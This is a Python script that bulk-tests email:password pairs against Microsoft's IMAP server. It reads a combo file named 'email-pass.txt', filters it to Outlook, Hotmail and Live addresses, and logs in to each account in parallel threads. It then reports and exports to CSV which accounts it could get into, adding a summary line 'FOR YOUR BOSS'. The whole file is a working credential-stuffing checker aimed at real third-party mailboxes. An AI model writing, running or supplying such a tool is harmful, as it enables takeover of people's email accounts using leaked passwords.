"""
Microsoft Inbox Access Checker
Tests actual IMAP access to Microsoft email accounts (Outlook.com, Hotmail, etc.)
"""
import imaplib
import csv
from datetime import datetime
from typing import List, Tuple, Dict
import concurrent.futures
import time

class MicrosoftInboxChecker:
    """Check actual inbox access for Microsoft email accounts"""
    
    # Microsoft IMAP settings
    MICROSOFT_IMAP_SERVER = "outlook.office365.com"
    MICROSOFT_IMAP_PORT = 993
    
    # Microsoft domains
    MICROSOFT_DOMAINS = [
        'outlook.com', 'hotmail.com', 'live.com', 'msn.com',
        'outlook.co.uk', 'hotmail.co.uk', 'live.co.uk',
        'outlook.de', 'hotmail.de', 'live.de',
        'outlook.fr', 'hotmail.fr', 'live.fr',
        'windowslive.com', 'passport.com'
    ]
    
    def __init__(self, timeout: int = 10):
        self.timeout = timeout
        self.results = []
        
    def is_microsoft_email(self, email: str) -> bool:
        """Check if email is a Microsoft account"""
        email_lower = email.lower()
        return any(email_lower.endswith(f'@{domain}') for domain in self.MICROSOFT_DOMAINS)
    
    def test_inbox_access(self, email: str, password: str) -> Tuple[bool, str]:
        """
        Test actual IMAP inbox access to Microsoft account
        Returns: (success, message)
        """
        # Only test Microsoft emails
        if not self.is_microsoft_email(email):
            return False, "Not a Microsoft email domain"
        
        try:
            # Connect to Microsoft IMAP server
            mail = imaplib.IMAP4_SSL(
                self.MICROSOFT_IMAP_SERVER,
                self.MICROSOFT_IMAP_PORT,
                timeout=self.timeout
            )
            
            # Try to login
            mail.login(email, password)
            
            # Try to select INBOX to verify access
            status, _ = mail.select('INBOX', readonly=True)
            
            # Logout
            mail.logout()
            
            if status == 'OK':
                return True, "Access granted - Login successful"
            else:
                return False, "Login succeeded but inbox access failed"
                
        except imaplib.IMAP4.error as e:
            error_msg = str(e).lower()
            if 'authentication failed' in error_msg or 'invalid credentials' in error_msg:
                return False, "Invalid credentials"
            elif 'login disabled' in error_msg:
                return False, "Login disabled (may need app password)"
            else:
                return False, f"IMAP error: {str(e)}"
                
        except TimeoutError:
            return False, "Connection timeout"
            
        except Exception as e:
            return False, f"Error: {str(e)}"
    
    def parse_email_pass_file(self, filepath: str) -> List[Tuple[str, str]]:
        """Parse email:password format file"""
        credentials = []
        
        try:
            with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
                for line_num, line in enumerate(f, 1):
                    line = line.strip()
                    
                    # Skip empty lines
                    if not line:
                        continue
                    
                    # Parse email:password format
                    if ':' in line:
                        parts = line.split(':', 1)
                        if len(parts) == 2:
                            email = parts[0].strip()
                            password = parts[1].strip()
                            
                            # Only include Microsoft emails
                            if self.is_microsoft_email(email):
                                credentials.append((email, password))
        
        except Exception as e:
            print(f"Error reading file: {e}")
        
        return credentials
    
    def check_single_credential(self, email: str, password: str, index: int, total: int) -> Dict:
        """Check a single email credential"""
        print(f"[{index}/{total}] Testing: {email}...", end=' ')
        
        success, message = self.test_inbox_access(email, password)
        
        result = {
            'email': email,
            'has_access': success,
            'message': message,
            'tested_at': datetime.now().isoformat()
        }
        
        status_icon = "✅" if success else "❌"
        print(f"{status_icon} {message}")
        
        return result
    
    def check_all_credentials(self, credentials: List[Tuple[str, str]], max_workers: int = 5) -> List[Dict]:
        """Check all credentials with parallel processing"""
        total = len(credentials)
        print(f"\n{'='*70}")
        print(f"Testing {total} Microsoft email accounts for inbox access...")
        print(f"{'='*70}\n")
        
        results = []
        
        # Use ThreadPoolExecutor for parallel checking
        with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as executor:
            futures = []
            
            for idx, (email, password) in enumerate(credentials, 1):
                future = executor.submit(
                    self.check_single_credential,
                    email, password, idx, total
                )
                futures.append(future)
                
                # Small delay to avoid overwhelming the server
                time.sleep(0.1)
            
            # Collect results
            for future in concurrent.futures.as_completed(futures):
                try:
                    result = future.result()
                    results.append(result)
                except Exception as e:
                    print(f"Error processing credential: {e}")
        
        self.results = results
        return results
    
    def generate_summary(self) -> Dict:
        """Generate summary statistics"""
        total = len(self.results)
        
        if total == 0:
            return {
                'total_tested': 0,
                'successful_access': 0,
                'failed_access': 0,
                'success_rate': 0.0
            }
        
        successful = sum(1 for r in self.results if r['has_access'])
        failed = total - successful
        success_rate = (successful / total) * 100
        
        # Categorize failures
        failure_reasons = {}
        for result in self.results:
            if not result['has_access']:
                reason = result['message']
                failure_reasons[reason] = failure_reasons.get(reason, 0) + 1
        
        return {
            'total_tested': total,
            'successful_access': successful,
            'failed_access': failed,
            'success_rate': success_rate,
            'failure_reasons': failure_reasons
        }
    
    def export_results(self, output_file: str = 'inbox_access_results.csv'):
        """Export results to CSV"""
        try:
            with open(output_file, 'w', newline='', encoding='utf-8') as f:
                writer = csv.DictWriter(f, fieldnames=['email', 'has_access', 'message', 'tested_at'])
                writer.writeheader()
                writer.writerows(self.results)
            
            print(f"\n✅ Results exported to: {output_file}")
            return True
            
        except Exception as e:
            print(f"\n❌ Error exporting results: {e}")
            return False
    
    def print_summary_report(self):
        """Print a formatted summary report"""
        summary = self.generate_summary()
        
        print(f"\n{'='*70}")
        print(f"📊 INBOX ACCESS CHECK SUMMARY REPORT")
        print(f"{'='*70}")
        print(f"Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"\n📈 STATISTICS:")
        print(f"  Total Microsoft Emails Tested:  {summary['total_tested']}")
        print(f"  ✅ Successful Inbox Access:      {summary['successful_access']}")
        print(f"  ❌ Failed Access:                 {summary['failed_access']}")
        print(f"  📊 Success Rate:                 {summary['success_rate']:.1f}%")
        
        if summary['failure_reasons']:
            print(f"\n❌ FAILURE BREAKDOWN:")
            for reason, count in sorted(summary['failure_reasons'].items(), key=lambda x: x[1], reverse=True):
                print(f"  • {reason}: {count}")
        
        print(f"\n{'='*70}")
        print(f"✨ FOR YOUR BOSS: {summary['successful_access']} accounts have inbox access")
        print(f"{'='*70}\n")


def main():
    """Main execution function"""
    import sys
    
    # File to check
    input_file = 'email-pass.txt'
    
    # Check if file exists
    import os
    if not os.path.exists(input_file):
        print(f"❌ Error: File '{input_file}' not found!")
        print(f"Please make sure '{input_file}' exists in the current directory.")
        sys.exit(1)
    
    # Initialize checker
    checker = MicrosoftInboxChecker(timeout=15)
    
    # Parse credentials
    print(f"📂 Reading credentials from '{input_file}'...")
    credentials = checker.parse_email_pass_file(input_file)
    
    if not credentials:
        print(f"\n❌ No Microsoft email accounts found in '{input_file}'!")
        print("This checker only validates Microsoft domains like:")
        print("  • outlook.com, hotmail.com, live.com, msn.com")
        sys.exit(1)
    
    print(f"✅ Found {len(credentials)} Microsoft email accounts to test\n")
    
    # Ask for confirmation
    print("⚠️  This will attempt to login to these accounts to verify inbox access.")
    response = input("Continue? (yes/no): ").strip().lower()
    
    if response not in ['yes', 'y']:
        print("Operation cancelled.")
        sys.exit(0)
    
    # Check all credentials
    results = checker.check_all_credentials(credentials, max_workers=5)
    
    # Print summary
    checker.print_summary_report()
    
    # Export results
    checker.export_results('microsoft_inbox_access_results.csv')
    
    print("✅ Done! Check the CSV file for detailed results.")


if __name__ == "__main__":
    main()
